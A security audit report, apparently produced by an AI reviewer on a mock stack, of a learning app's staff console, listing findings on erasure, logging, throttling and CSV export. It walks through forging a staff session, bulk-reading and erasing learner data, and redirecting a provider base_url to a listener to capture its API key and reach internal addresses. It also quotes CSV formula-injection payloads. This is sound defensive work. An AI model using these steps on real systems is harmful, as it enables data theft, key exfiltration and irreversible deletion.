# B3f — Backend security: Staff console (404 contract, audit, erasure, probe, CSV export)

- **Stage:** B3 (backend security), slice f (scope map §4.2 row B3f): `backend/console/**` (50 files, 5,508 lines), plus `credits/erasure.py` and `llm_registry/{probes,providers,redaction}.py` read for what the console calls.
- **Agent:** audit backend-security reviewer, Sonnet 5.5 · **Baseline:** tag `audit-baseline-2026-11-21` = `c56dc680c3c238d948894a63bb2b21cc09182bcb` (`git diff --stat audit-baseline-2026-11-21 HEAD` empty; the working tree equals the tag).
- **Date:** 2026-11-26 (probes and addenda finished 2026-11-28) · **Mode:** mock, local audit stack (`socra-audit`: db, redis, backend, worker, fake-llm; frontend and beat not started; provider keys blank, checked by name: `GEMINI_API_KEY`, `GROQ_API_KEY`, `OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `LLM_TRACING`, `LANGSMITH_API_KEY`, `LANGFUSE_SECRET_KEY` all unset in the backend container). No off-machine request, no live call. **Live tokens / spend:** 0 / $0.00.
- **Data used:** `audit_seed` personas (`staff`, `new-learner`; passwords read into memory from `personas.local`, never printed) and four throwaway synthetic learners made by the probes through the real sign-up (`audit-erase-*@example.test`, `audit-f-wallet@example.test`). The one "secret" that appears in a proof is the fake LLM's key, whose value is the word `fake`.
- Probes and raw outputs: `docs/audit/2026-11-21/B3f/` (`lib.py`, `p1_contract.py/.out`, `p2_forged_staff_inprocess.py/.out`, `p3_erasure.py/.out`, `p3b_residue.out`, `p4_listener.py`, `p4_probe_exfil.out`, `p5_staff_actions.py/.out`, `p6_csv.py/.out`, `p7_assignment_throttle.py/.out`).
- **Lens:** what an attacker gets from, through or around the console (a learner, a visitor, a stolen or forged staff session, a malicious staff member). Design and behaviour are B1f's and B2f's (B2f-001..014 are confirmed or deepened here, not repeated).

## Summary

The perimeter is solid. All 44 URL patterns (58 method/path probes, including wrong verbs and look-alike paths) answer a visitor and a signed-in learner with `404`, before the throttle, with `Cache-Control: no-store`; every write is in the staff throttle's 120/min budget, which holds (request 121 is a 429); no field a client should not set is settable (`api_key_env`, `kind`, `provider`, `is_staff`, `balance`, `is_sample`, `id` and `base_url` in a binding's params are all refused or ignored); there is no raw SQL, `eval`, pickle, outbound HTTP or `mark_safe` in the app (one deliberate `percentile_cont` template whose number is cast with `float()`); the console frontend has no `dangerouslySetInnerHTML`; and the usage CSV is formula-safe for the usual payloads.

The weakness is what one staff session is allowed to do, with no brake and almost no trace. The same session that B3a-002 can forge from the public `.env.example` key (200 on `/learners`, `/payments`, the erasure preview: proof P2) lists every learner's name, email, profile and sign-up address, erases any non-staff learner irreversibly with only the typed email (which the same screen shows) and at up to 120 a minute, gives unlimited credits, and leaves no entry for any read or refused attempt (B3f-001). Erasure itself is incomplete in three places that the database dump shows: the staff-typed reason on the append-only ledger, the sign-up approval reason in the change log (B2f-001 confirmed) and a published testimonial, which stays on the public landing page after its learner is erased (B3f-002). A provider's `base_url` is a working key-exfiltration and internal-fetch lever wherever an OpenAI-compatible or Ollama provider exists (the mock stack has one; the default production registry does not): proven, with the response body of the internal service reflected back (B3f-003). Staff two-factor is not built (roadmap "Open work"): given the above I recommend treating it, or a network allow-list in front of `/api/console` and `/admin`, as a launch blocker.

| Severity | Count | IDs |
|---|---|---|
| Critical | 0 | |
| High | 1 | B3f-001 |
| Medium | 2 | B3f-002, B3f-003 |
| Low | 5 | B3f-004, B3f-005, B3f-006, B3f-007, B3f-010 |
| Info | 2 | B3f-008, B3f-009 |

---

## 1. Endpoint matrix

Shared by all 44 patterns unless a row says otherwise. **A** = `CookieJWTAuthentication` (httpOnly `lc_access` cookie, or `Authorization: Bearer`); an unusable token is a `401`. **P** = `ConsolePermission` (`IsAdminUser`: `is_staff`, read from the database on every request; anyone else gets `404`, signed in or not; permission runs before the throttle and before the method is looked up, so a wrong verb is `404` for a learner and `405` for staff). **T** = `ConsoleRateThrottle`, 120/min per staff user (proof P7: 120 x 200, request 121 -> 429, `Retry-After` 59; a learner's 200 console calls are 200 x 404 and spend nothing). **C** = CSRF: enforced for cookie-authenticated unsafe methods by `CookieJWTAuthentication` (`X-CSRFToken` against the `csrftoken` cookie); a Bearer request skips it. Object scope is "any id": a console view is staff-global by design, so there is no per-user ownership check, and an id of the wrong kind is `404`.

Verdict key: **OK** = behaves as designed and safe; **OK (see Fn)** = safe except for the finding named.

| Endpoint | Auth / perm / throttle / CSRF | Object scope | Input limits | Verdict |
|---|---|---|---|---|
| `GET /console/overview` | A P T | none (aggregates) | `range` choice | OK |
| `GET /console/usage` | A P T | none | `range`, custom <= 366 days, `provider/model/node` free strings used as equality filters, `outcome` choice | OK |
| `GET /console/usage/export.csv` | A P T | none | same filters; streams every matching row; formulas defused (P6) | OK (see B3f-008) |
| `GET /console/runs`, `GET /console/runs/<run_id>` | A P T | any run of any learner; `run_id` parsed as UUID, else 404 | `q` free text `icontains` (ORM, parameterised), `status`/`graph` checked against enums, `page_size` <= 100 | OK (see B3f-001: reads learner data, unlogged) |
| `POST /console/runs/<id>/retry`, `.../cancel` | A P T C | any run | no body | OK (see B3f-010) |
| `GET /console/providers`, `PATCH /console/providers/<key>` | A P T C | any provider | only `rpm_limit` (>= 1), `base_url` (URLField), `enabled`; others 400 | OK (see B3f-003) |
| `GET/POST /console/models`, `PATCH/DELETE /console/models/<id>` | A P T C | any model | strict field list, params checked by the provider profile's allow-list, `name` <= 150, ints >= 1 | OK (list body is a 500: B2f-006) |
| `POST /console/models/<id>/probe` | A P T C | any model | no body; up to 5 real provider calls inside 20 s | OK (see B3f-003, B2f-003) |
| `GET /console/nodes`, `PUT /console/nodes/<key>` | A P T C | any step | whole-object validation; `max_attempts` <= 10, `max_retries` <= 10 per layer, <= 10 layers, `timeout_s` <= 600 | OK |
| `GET /console/profiles`, `POST /console/profiles/<name>/preview` | A P T C | seed profiles | no body; writes nothing | OK |
| `GET/PATCH /console/flow-settings` | A P T C | singleton | model form validation; no upper bounds (B2f-002) | OK (B2f-002) |
| `GET /console/learners` | A P T | every account | `q` `icontains`, `verification` choice, `page_size` <= 100; returns email, name, profile choices, staff flag | OK (see B3f-001) |
| `GET/PATCH /console/learners/<uuid>/wallet` | A P T C | any learner | `credits_exempt` bool only (extra keys ignored, P7) | OK (B3c-004: no own-account guard) |
| `POST /console/learners/<uuid>/wallet/adjust` | A P T C | any learner, **including the staff user's own** and an erased one | `amount` int != 0 with no bound (>= 2^31 - 1 is a 500), `reason` 1..500 chars (5 accepted), `token` UUID | see B3f-004 |
| `GET/DELETE /console/learners/<uuid>/erasure` | A P T C | any non-staff, non-self, not yet erased learner | `confirm_email` must equal the account's own email (case-insensitive) | see B3f-001, B3f-002 |
| `GET /console/learners/<uuid>/verification` | A P T | any learner | none; returns sign-up IP, mail log, code states (never a code) | OK (see B3f-001) |
| `POST .../verification/resend`, `/unlock`, `/mark-verified` | A P T C | any open learner | `reason` >= 10 chars for mark-verified; resend has no cooldown | see B3f-006 |
| `GET /console/signups`, `POST /console/signups/<uuid>/resend|unlock|approve` | A P T C | any waiting sign-up | `q`; approve needs `reason` >= 10 chars | OK (B2f-001 confirmed: B3f-002) |
| `GET /console/abuse`, `GET/PUT /console/auth-settings` | A P T C | singleton | `captcha_enabled` bool; refuses on without keys (409) | OK |
| `GET /console/credits`, `PATCH /console/credits/prices/<key>`, `/plans/<key>`, `/settings` | A P T C | existing keys only (404 for a made-up key); plan key read-only | `credits` int >= 0, no maximum; plan and settings by the models' own validators; every change audited, a repeat is a no-op | OK (see B3f-004) |
| `GET /console/payments`, `/payments/shortfalls`, `/revenue` | A P T | all orders | `status`/`gateway` equality, `q` `icontains` | OK (money: B3c) |
| `POST /console/payments/<uuid>/refund`, `POST /console/refunds/<int>/mark-failed` | A P T C | any order / attempt | `token` UUID, `amount` rupees string | OK (money: B3c) |
| `GET/POST /console/testimonials`, `POST .../reorder`, `PATCH/DELETE .../<int>` | A P T C | any row | name 80, context 80, quote 300, rating 1-5; publishing needs consent and not-sample (model and DB constraint); `is_sample`/`position` not settable (P7) | OK |
| `GET /console/audit` | A P T | all entries | cursor, `page_size` <= 100; no filters | OK (B2f-010) |

**404 contract, measured (P1, 58 probes per caller):**

| Caller | Result |
|---|---|
| anonymous | 58 x `404` |
| signed-in learner, with CSRF header | 58 x `404` |
| junk `Authorization: Bearer x.y.z` | 55 x `401`, 3 x `404` (the three paths that do not exist) |
| signed-in learner, unsafe request without `X-CSRFToken` | 30 x `403`, 28 x `404` |
| staff | every list/read route `200`; `DELETE /overview` is `405`; `/api/console/` is `404` |

---

## Findings

### B3f-001 — One staff session reads every learner's data and can erase learners irreversibly, with no brake, no step-up, no undo and no trace of the reads
- Severity: High
- Confidence: Confirmed (proofs P2, P3, P5, P7; the forging step is B3a-002)
- Category: security (blast radius of the staff credential)
- Where: `backend/console/views/erasure.py` and `services/erasure.py:69-88` (`LearnerErasure.erase`), `credits/erasure.py:219-299` (`AccountErasure`), `views/people.py` (`LearnerListView`), `views/signin.py` (`LearnerVerificationView`), `views/runs.py`; `console/access.py` (`ConsolePermission` is the only gate); roadmap "Open work: staff 2FA"
- Attack narrative:
  1. **Attacker:** anyone who can get a staff session. Three ways exist today: forge a token from the public placeholder `DJANGO_SECRET_KEY` of `.env.example` (B3a-002, no password), guess the staff password at the Django admin login, which has no rate limit (B3a-007), or phish it (no second factor, B3a-017).
  2. **Steps:** `GET /api/console/learners?page_size=100` and page the cursor: every learner's name, email, profile choices, staff flag, verification state. `GET .../learners/<id>/verification` adds the sign-up IP, the mail log and code states. `GET /api/console/runs?q=` and `/runs/<id>` add each learner's topics and up to 20,000 characters of rejected model output per call. Then `DELETE .../learners/<id>/erasure {"confirm_email": "<the email from step 1>"}` for each one: the confirmation is a typo guard, not a control, because the list and the preview hand the attacker the exact string.
  3. **Gain:** a full copy of the learner base's personal data, followed by irreversible deletion of every non-staff learner's lessons, quizzes, checkpoints, tokens and identity (the account row is anonymised in place and cannot be restored; the ledger stays with no name), at the throttle's 120 requests a minute, about 7,000 an hour. Nothing alerts anyone, and nothing in the change log records the reads.
- Evidence:
  ```
  P2  forged token for staff:   {'overview': 200, 'learners': 200, 'audit': 200, 'credits': 200, 'payments': 200, 'erasure-preview': 200}
      forged token for learner: {'overview': 404, 'learners': 404, 'audit': 404, 'credits': 404, 'payments': 404, 'erasure-preview': 404}
      forged staff: learners listed: 10 of 10 | fields per row: ['education_level','email',...,'is_staff','joined_at',...,'name',...]
  P3  wrong email -> 400 | blank body -> 400 | erase target: 200 {'erased': True, 'lessons': 1, 'credits_forfeited': 35, 'refresh_tokens': 1, ...}
      erase again -> 409 | target still signs in? 403 | old access cookie still works? 401
  P5  3 reads of learner data (verification panel with IP, learners list, run search): new entries = 0
      7 refused or failed writes: new entries = 1 (a successful adjust)
  P7  staff: {200: 120, 429: 10}, first 429 at request 121
  ```
  (The 404 contract is kept for a forged *learner* token, which is simply a learner.)
- Impact: the whole learner database, which is mostly school students and minors, is one stolen credential from being copied and destroyed. This is the data-loss and privacy-breach end of the severity guide, gated only by how likely a staff credential is to leak, which the three open findings above make "moderate".
- Recommended fix:
  1. **Launch blocker (B3a-017):** staff two-factor, or until it exists a network allow-list in front of `/api/console` and `/admin` (VPN or the owner's address) and the B3a-002 and B3a-007 fixes.
  2. Step-up for the destructive writes: re-enter the staff password (or a fresh code) for erasure, wallet adjust, refund, price and plan edits; one `AuditEntry` read per session is not enough.
  3. Erasure: a 7-day "scheduled for erasure" state that blocks sign-in at once and purges later (cancelable), a cap of N per staff per hour with a `429` named `erasure_rate`, and an overview attention item for any erasure burst. Put the learner's email in the confirmation only after the person types it, not in the preview body.
  4. Log reads of learner data (B2f-005): `learner.view` / `run.view` / `verification.view` once per staff, target and hour; also log refused attempts as `*.refused`.
  5. Tests: erasure over the cap is 429; erasure of a scheduled account can be cancelled; a read writes one entry and a second within the hour none (fail-without: P5's `new entries = 0`).
- Fix size: M (1, 4 are S; 2, 3 are M)
- Related: B3a-002, B3a-007, B3a-017, B3c-004, B2f-005, F2d-008, F2e-002

### B3f-002 — Erasure leaves a person's words in three places: the append-only ledger, the change log, and the published landing-page testimonial
- Severity: Medium
- Confidence: Confirmed (proof P3, P3b: the whole database was dumped before and after and searched for synthetic markers)
- Category: privacy
- Where:
  - `backend/console/services/wallets.py:66` (`self.ledger.adjust(user, amount, key, reason=reason, actor=...)` writes the typed reason and the staff email into `CreditTransaction.meta`) against `credits/erasure.py:101` (`"credits.CreditTransaction.user": (KEPT, "the append-only ledger; carries no email or name")`);
  - `credits/erasure.py:155-157` (`AccountTraces.audit` selects `target_id == user.pk` only), `console/services/signups.py:128-137` (`signup.approved` has the pending row as target and the typed reason in `after`): B2f-001, confirmed;
  - `marketing.Testimonial` has no link to a user, is not in `UserDataMap`, and `console/services/testimonials.py:36` writes the quote and name into a `testimonial.create` entry that the erasure does not select.
- Evidence (P3 after `DELETE .../erasure` of a learner who had a wallet adjustment reason, an approved sign-up reason and a published testimonial; markers are synthetic):
  ```
  AFTER hits (marker -> tables still holding it):
    email  none | pending email  none | name  none | topic  none | notes  none | pending name  none
    credit reason    {'credits_credittransaction': 2}
    approve reason   {'console_auditentry': 2}
    testimonial      {'console_auditentry': 2, 'marketing_testimonial': 2}
  P3b ledger row 29: {"actor": "audit-staff@example.test", "reason": "ZZREASONADJUST Mr Target phoned on 98765 43210"}
      public /api/public/testimonials still returns: ['ZZTESTIMONIAL loved it', 'ZZTESTIMONIAL loved it']
  ```
  What the erasure did remove, in the same dump: the account email and name, the profile, lessons, questions, checkpoints, quizzes, mail rows, codes, sign-up record, refresh tokens (counts: 0 residual in `accounts_signuprecord`, `accounts_verificationcode`, `token_blacklist_outstandingtoken` for the erased accounts), and the `credits.adjust` entry's reason in the change log (`change_log_entries_cleaned: 1`).
- Impact: three promises are broken. (a) The ledger, which `UserDataMap` says carries no name, keeps whatever staff typed ("Mr Target phoned on 98765 43210") for ever, because rows are append-only. (b) The sign-up reason, which staff are told to fill with how they confirmed the person, stays in the change log. (c) A learner who was quoted by name on the public page stays quoted after their account is erased, and the erasure screen does not mention testimonials. Staff-only for (a) and (b); public for (c).
- Recommended fix: (a) stop storing free text on the ledger row: keep `reason` only in `AuditEntry` (which can be scrubbed) and put a short code (`goodwill`, `refund_followup`) in `meta`, or add `meta` scrubbing as an explicit, tested exception to append-only; (b) select entries by `Q(target_id=pk) | Q(after__learner_id=str(pk)) | Q(before__learner_id=...)` in `AccountTraces.audit`; (c) add a nullable `Testimonial.learner` link set when staff create one from a learner, list "published testimonials that quote this learner" in the erasure preview, and unpublish and delete them in `forget()` (and their `testimonial.*` entries). Add all three to `UserDataMap` and its guard test, and an erasure end-to-end test that dumps the database and searches for the markers (P3 turned into a test; fail-without: P3 as it stands).
- Fix size: M
- Related: B2f-001, B3b-006, RT-04, `docs/architecture` UserDataMap

### B3f-003 — A provider's `base_url` sends the provider's key to any URL and fetches any IP address, and the model test shows the reply; the test is also invisible to usage and spend
- Severity: Medium (Low in the default production registry: only an OpenAI-compatible or Ollama provider accepts a `base_url`, and neither is seeded there)
- Confidence: Confirmed on the mock stack (its `fake` provider is `openai_compatible`); B2f-011 and B2f-003 confirmed over HTTP
- Category: security
- Where: `console/serializers.py:ProviderUpdateSerializer.base_url` (`URLField`), `llm_registry/models.py:84-89` (`Provider.clean` allows a URL for exactly those two kinds), `llm_registry/providers.py:36-39` (the key and the URL go into the client together), `console/views/registry.py:157-168` (`ModelProbeView.post`), `console/services/probing.py`
- Attack narrative: a staff session (see B3f-001) that cannot read the server's environment sets the provider's `base_url` to a listener it controls, and presses "Test". The next request carries the provider's real key in `Authorization: Bearer <key>`. A listener on loopback also shows the SSRF side: the probe's `error` text reflects the internal service's reply.
- Evidence (P4; listener inside the backend container; the key is the fake LLM's `fake`):
  ```
  PATCH /api/console/providers/fake {"base_url": "http://127.0.0.1:9999/v1"} -> 200
  POST  /api/console/models/1/probe -> 200 ok: False
  probe error text: text: OpenAIAPIError: Error code: 500 - {'error': {'message': 'INTERNAL-SERVICE-BODY secret-config-value=hunter2-demo', ...}}
  listener saw: {"path": "/v1/chat/completions", "authorization": "Bearer fake", "host": "127.0.0.1:9999"}  (x3)
  ModelCall rows before 18, after 18      <- the calls are in no usage figure, budget or CSV (B2f-003)
  PATCH http://169.254.169.254/latest/ -> 200 | http://user:pw@127.0.0.1:9999/ -> 200 | http://redis:6379/ -> 400 (no dot) | file:// and ftp:// -> 400
  ```
  The other doors are shut: `api_key_env` and `kind` are refused (`This cannot be set here`), `default_params` and a binding's `overrides.params` take only the provider profile's allow-list (`api_key`, `base_url`, `model_kwargs` are 400). So the key *variable* cannot be changed, only where the key goes.
- Impact: key theft and an internal fetch with the reply shown, from a stolen staff session, wherever such a provider exists (the e2e and audit stacks always have one). On a cloud host the metadata address `169.254.169.254` is accepted. A chain also reaches B1j: the registry then points a lesson step at a model the attacker runs, whose output is the code the build compiles and the headless browser (B1j-001/002: scan bypasses, `--no-sandbox` as root) renders; the console is not a *direct* route to that code, but this is the way in. The probe makes 4-5 real provider calls a click, unmetered, and ignores `enabled` and `rpm_limit` (B2f-003), so at 120 clicks a minute it can use a provider's free-tier requests-per-minute and make real lessons fail.
- Recommended fix: make `base_url` read-only in the console (an operator sets it in the admin); where it must stay editable, accept only `https`, resolve the host and refuse private, loopback, link-local and metadata ranges with the media `UrlGuard`, and refuse `user:pass@`. Run the probe through the gateway (B2f-003: `ModelCall` rows, rpm window, enabled check) with a per-model cooldown of 30 s. Tests: a guard fake refuses `http://169.254.169.254/` and `http://127.0.0.1/`; a probe writes a `ModelCall` row; a second click inside the cooldown makes no call (fail-without: the P4 transcript).
- Fix size: S (base_url) + M (probe through the gateway)
- Related: B2f-011, B2f-003, B1j-001, B1j-002, B1j-003, B3g (key handling)

### B3f-004 — The console's writes that create value have no ceiling and the reason rule is uneven
- Severity: Low
- Confidence: Confirmed (P5)
- Category: security (separation of duties, input limits)
- Where: `console/serializers_credits.py:96-110` (`AdjustInputSerializer`: `amount` has no maximum, `reason` has `max_length` only), `:50-52` (`PriceInputSerializer.credits` min 0, no maximum), `console/services/wallets.py:59-76`; `services/signups.py:30` and `learner_verification.py:22` (the 10-character rule that wallet adjust lacks)
- Evidence (P5, learner started at 30 credits):
  ```
  amount 2147483647 -> 500 | 2147483648 -> 500 | 10**12 -> 500 | 2**63 -> 500     (rolled back; balance unchanged)
  amount -1000000 -> 400 | 0 -> 400 | 1.5 -> 400 | "7" -> 200 (balance 37)
  reason 501 chars -> 400 | whitespace -> 400 | "short" (5 chars) -> 200
  same token twice -> 200, 200, balance moved once | token "not-a-uuid" -> 400
  ```
  B3c-004 already shows the staff user can give itself credits (no own-account guard).
- Impact: a typo or a stolen session can give about two billion credits in one call, and an overflow is a bare 500 (HTML under DEBUG). A 5-character reason satisfies the "reason is required" rule while sign-up approval needs 10. Price edits can set any price including 0 (free lessons, valid by design, PR-13) with no confirmation; they are audited (`credits.price`, before and after) and apply to later holds only (B3c).
- Recommended fix: `max_value` on `amount` (for example 1,000 per call, and a daily total per staff in the service), `min_length=10` on `reason`, a 409 `cannot_change_own_wallet` (B3c-004), and an upper bound on `credits` in a price edit with a confirmation field for 0. Tests in `tests/console/test_wallet_panel.py` and `test_credit_config.py`.
- Fix size: S
- Related: B3c-004, B2b-007, F2e-002, PR-13

### B3f-005 — The "404 for everyone" contract is observable: a junk token and a missing CSRF header tell a caller the console exists, route by route
- Severity: Low
- Confidence: Confirmed (P1; B2f-007 deepened from 3 routes to all 58 probes)
- Category: security (information disclosure)
- Where: `accounts/authentication.py:20-39` (authentication runs before `ConsolePermission`), `console/access.py`
- Evidence: junk Bearer: 55 x `401` and 3 x `404`, where the three `404` are exactly the paths that do not exist; a signed-in learner's unsafe request without the CSRF header: 30 x `403` and 28 x `404`.
- Impact: anyone can tell a real console route from a made-up one, so the contract does not hold under a probing caller. The route list is in the public repository and the frontend bundle, so the secret kept is small; the risk is the false assurance.
- Recommended fix: as B2f-007 (a console-first permission check, or an early `NotFound` for `/api/console/` paths when the user is not staff before CSRF and token errors), and say in `docs/reference/api.md` that a bad token is `401` on purpose. Test: P1 as a test over the URLconf.
- Fix size: S
- Related: B2f-007, F2d-001

### B3f-006 — Staff resend and approve have no cooldown or cap
- Severity: Low
- Confidence: Confirmed for resend (P7); Likely for approve (code)
- Category: security (abuse by staff, or by a stolen session)
- Where: `console/services/learner_verification.py:87-97` (`resend` calls `LoginVerification.start` with no `CodeLimits.SEND` check), `services/signups.py:122-138` (`approve`: 30 credits each, no daily cap), `learner_verification.py:120-135` (`mark_verified`)
- Evidence: `8 quick resends -> [200 x 8] | mails queued: 8` for one unverified account (the public flow has a per-address cooldown and hourly send limits).
- Impact: up to 120 sign-in code emails a minute to one person (harassment and sender-reputation damage), and each approved sign-up or hand-verified account gets the signup credits, so a stolen session can mint verified, funded accounts by the hundred. Low because it needs staff, and approve needs a pending row (an attacker with a staff session can make those through the public sign-up).
- Recommended fix: apply the same `CodeLimits.SEND` per-address limits to the console resend (refuse with `409 too_soon`), and count staff approvals and hand-verifications per day on the overview's attention list.
- Fix size: S
- Related: B3a-001, B3c-004

### B3f-007 — The change log keeps neither reads nor refused attempts, and it is an ordinary table
- Severity: Low
- Confidence: Confirmed (P5)
- Category: security (accountability)
- Where: `console/audit.py`, `console/models.py` (no trigger), `credits/erasure.py:204-207` (`AuditEntry.objects.filter(pk=...).update(...)` is part of erasure)
- Evidence:
  ```
  7 refused or failed writes (wrong erasure email x5, erase self, short reason, bad flow settings): new entries = 1  (the one that succeeded)
  triggers on console_auditentry: none | app role UPDATE/DELETE: t|t | ledger: credits_transaction_append_only exists
  ```
  Money edits are audited well: wallet adjust, exempt, price, plan, settings, refund, erase and every registry write each write one entry with before and after in the same transaction, a repeat writes none, and the two Retry/Probe exceptions are B2f-008.
- Impact: a staff member (or an intruder with the app's database role) can read everything, fail a hundred times while guessing, and edit or delete the log, leaving nothing. The brief's "never edited" holds by convention only.
- Recommended fix: log refused attempts of the destructive endpoints (`learner.erase_refused`, with the reason code), log detail reads (B2f-005), and give the log the ledger's append-only trigger with the erasure scrub as the one allowed update (a `SECURITY DEFINER` function or a session flag the trigger checks). Tests: a refused erase writes an entry; an UPDATE outside the scrub raises (fail-without: `has_table_privilege` and the empty trigger list above).
- Fix size: M
- Related: B2f-005, B2f-008, B3b-005

### B3f-008 — Usage CSV: the formula guard works; only `error` can hold learner-influenced text
- Severity: Info
- Confidence: Confirmed (P6, over HTTP)
- Where: `console/services/usage.py:168-202` (`UsageCsv`)
- Evidence: the export has 19 columns (`created_at, node, provider, model, attempt, ..., lesson_id, quiz_id, run_id, error`): **no learner name, email or topic**. Of those, `node`, `provider` and `model` come from the registry; `error` is a provider's message, redacted for keys (`Redactor`). With `error` set to each payload and the file fetched and parsed:
  ```
  '=1+1' -> "'=1+1"  '+1+1' -> "'+1+1"  '-1+1' -> "'-1+1"  '@SUM(A1)' -> "'@SUM(A1)"  '\t=1+1' and '\r=1+1' -> prefixed
  "=cmd|' /C calc'!A0" -> "'=cmd|' /C calc'!A0"
  ' =1+1' (leading space), '\n=1+1', full-width '＝1+1' -> unchanged (Excel and Sheets read these as text)
  headers: text/csv; charset=utf-8, attachment; filename="socra-usage-30d-<date>.csv", Cache-Control: no-store
  ```
  A custom range of 366 days is `200`, 367 is `400`.
- Impact: none found. Two notes: leading-space and leading-newline cells are not defused, which is safe in Excel but unproven in LibreOffice; and the stream is buffered whole under ASGI (B1f-001), so a year-long export on a large table is a memory spike (B1f-001 owns it).
- Recommended fix: none required; optionally strip leading whitespace and newlines before testing the first character, and keep the test table in `tests/console/test_usage_csv.py` (add the leading-space and fullwidth cases).
- Fix size: S
- Related: B1f-001

### B3f-009 — Stored XSS from a learner to staff: no path found
- Severity: Info
- Confidence: Likely (code; F3 owns the verdict on the frontend)
- Where: `frontend/components/console/**`, `app/console/**`
- Evidence: `grep -rn "dangerouslySetInnerHTML|innerHTML"` over those folders and `lib/console*`: no match; no markdown renderer is imported; the learner-controlled values (`topic`, `learner_name`, `rejected_output`, `error`, a learner's name and email, a testimonial) are rendered as React text nodes (`run-model-calls.tsx:30-32`), and the only dynamic `href`s are built from UUIDs and a fixed route. The API returns JSON only.
- Impact: none found; a name like `<script>` is shown as text.
- Recommended fix: none; F3 should keep a lint rule against `dangerouslySetInnerHTML` under `components/console`.
- Fix size: n/a

### B3f-010 — A staff Retry spends the learner's credits and is a third door into B3b-001
- Severity: Low (B3b-001 itself is Critical and now Confirmed, see the "Probe results" addendum in `B3b-credits.md`; this is only the console's route into it)
- Confidence: Likely for the console route (code; a staff Retry was not run); Confirmed for the learner route it shares
- Category: correctness / security
- Where: `console/services/runs.py:222-233` (`RunActions.retry`) -> `lessons/services.py:244-263` (`LessonService.retry`: `self.metering.ask_again(lesson)` reserves from the lesson owner's wallet, takes no lock)
- Impact: the learner did not ask for the retry, and a staff Retry that races a learner's Retry or another staff's is the unlocked path of B3b-001. B3b-001 is confirmed (10 parallel Retries gave ten `202`s and one reserve, and a whole lesson for 0 credits), so staff and a learner can start parallel runs on one reserve; staff pressing a Retry button twice is enough. A learner with no credits gets a `402` from a console route (the only non-404 error besides `409`). Unverified here: B2f-014 item 1.
- Recommended fix: fix B3b-001 at the seam (row lock on the lesson, one reserve per retry); show the staff what the retry costs the learner before it runs.
- Fix size: S (the seam fix is B3b's)
- Related: B3b-001, B2f-014

---

## What's good (a fix must not break these)

- The 404 contract for visitors and signed-in learners on every route and every verb, decided before the throttle and before the method lookup, plus `Cache-Control: no-store` on all console responses, including the 404.
- Strict field lists: `RejectUnknownFields` on providers, models, routing and flow settings; wallet and testimonial inputs ignore `balance`, `user`, `is_staff`, `is_sample`, `position`, `id`; the provider key variable name and kind cannot be edited; `default_params` and a binding's params go through the provider profile's allow-list.
- Erasure guards: your own account, staff and superuser accounts, an erased account, a blank or wrong `confirm_email` are all refused (`409` with a code, or `400`); the account row is anonymised, sign-in returns 403 and the old access cookie 401 at once; tokens, codes, mail, sign-up record, lessons, checkpoints and quizzes are gone in the database dump.
- Write discipline: one audit entry per change inside the change's transaction; no entry for a no-op on wallet, price, plan, settings, testimonial and challenge switch; reasons required on hand-verify and approve; the wallet token makes a double click move credits once (P5).
- Throttle holds at 120/min per staff user (P7), refused requests spend none of it.
- No raw SQL, `eval`, pickle, shell-out, `mark_safe` or HTTP client in `backend/console`; `PercentileCont` casts its number; no secret value in any console body (provider rows show the variable name and a boolean).
- The CSV export defuses `= + - @ \t \r` and keeps names, emails and topics out of the file.

## Not reproduced / answers to the questions in the brief

- **Mass assignment** through console serializers: not reproduced (P7, 10 attempts).
- **Stored XSS learner -> staff**: not found (B3f-009).
- **CSV formula injection** with `=`, `+`, `-`, `@` in names, emails, topics: those fields are not in the export; in `error` the payloads are defused (B3f-008).
- **Do console price edits leave an audit trail, and apply only to new actions?** Yes: `credits.price` entries with before and after, a new `ActionPrice` row, a hold already placed is unchanged (`console/services/credit_config.py`, `PriceCatalog.revise`; the money side is B3c).
- **Staff two-factor:** not built (roadmap "Open work"). **Recommendation: blocks launch**, or an allow-list in front of `/api/console` and `/admin` until it exists (B3f-001).
- **B1j-001/002 reach from the console:** no direct route; conditional chain through `base_url` (B3f-003). The console never accepts generated code.
- **B3a-002 forged staff token:** proven to open the whole console; the 404 contract is kept for a forged learner token (P2).

## For B4/D1

1. Staff two-factor or a network allow-list for `/api/console/*` and `/admin/` (reverse proxy rule on the path), before launch.
2. Run the backend with the production check that refuses the template `DJANGO_SECRET_KEY` as a start-up error (B3a-002).
3. Provider spend caps at the vendor (the console probe and Retry are outside the credit system: B2f-003, B3b-001).
4. Database role: the app's role should not be able to `UPDATE`/`DELETE` `console_auditentry` outside the erasure scrub, or `TRUNCATE` the ledger (B3b-005).
5. If a cloud host is used, block `169.254.169.254` from the backend and worker containers at the network level (B3f-003 accepts it as a `base_url`).
6. Alerting on the console: a burst of `learner.erase`, `credits.adjust` or `model.probe` entries.

## Coverage ledger

| Unit | Status |
|---|---|
| `access.py`, `errors.py`, `pagination.py`, `periods.py`, `outcomes.py`, `audit.py`, `models.py`, `admin.py`, `apps.py`, `urls.py` | reviewed |
| `views/base.py`, `overview.py`, `usage.py`, `runs.py`, `registry.py`, `routing.py`, `settings.py`, `people.py`, `signin.py`, `testimonials.py`, `credits.py`, `erasure.py`, `payments.py` | reviewed (all 44 patterns in the matrix; probed over HTTP: P1, P4, P5, P6, P7) |
| `serializers.py`, `serializers_auth.py`, `serializers_credits.py`, `serializers_testimonials.py` | reviewed (input limits in the matrix) |
| `services/erasure.py`, `credits/erasure.py` | reviewed and probed end to end (P3, P3b) |
| `services/probing.py`, `registry.py`, `llm_registry/{probes,providers,redaction}.py`, `profiles.py` (param allow-list) | reviewed and probed (P4, P7) |
| `services/usage.py` (`UsageCsv`) | reviewed and probed (P6) |
| `services/signups.py`, `learner_verification.py`, `learners.py`, `abuse.py`, `testimonials.py`, `wallets.py`, `credit_config.py`, `flow_settings.py`, `health.py`, `payments.py` | reviewed |
| `services/runs.py` | reviewed (Retry semantics by code only: B3f-010) |
| `services/routing.py` | partial: header, data classes and the validator's contract read; its checks exercised through P7 (a `base_url` in `overrides.params` is refused); the remaining 280 lines are validation and presenters with no I/O |
| `services/overview.py`, `attention.py`, `revenue.py`, `prices.py` (last 40 lines) | partial: aggregate reads over `ModelCall`, lessons and payments; grepped for raw SQL, outbound calls and unsafe formatting (none); not read line by line |
| Money paths (refund, plan edit, shortfall) | covered by B3c; here only the console route and its limits |
| `tests/console/**` | not read (B2f ran them: 99% coverage); this slice proves by HTTP instead |
| Dependencies and `pip-audit` | not in this slice (B3a-008, B3g) |
| Django admin `AuditEntryAdmin` read-only methods | reviewed (code); never executed by a test (B2f-013) |

## Commands run

```
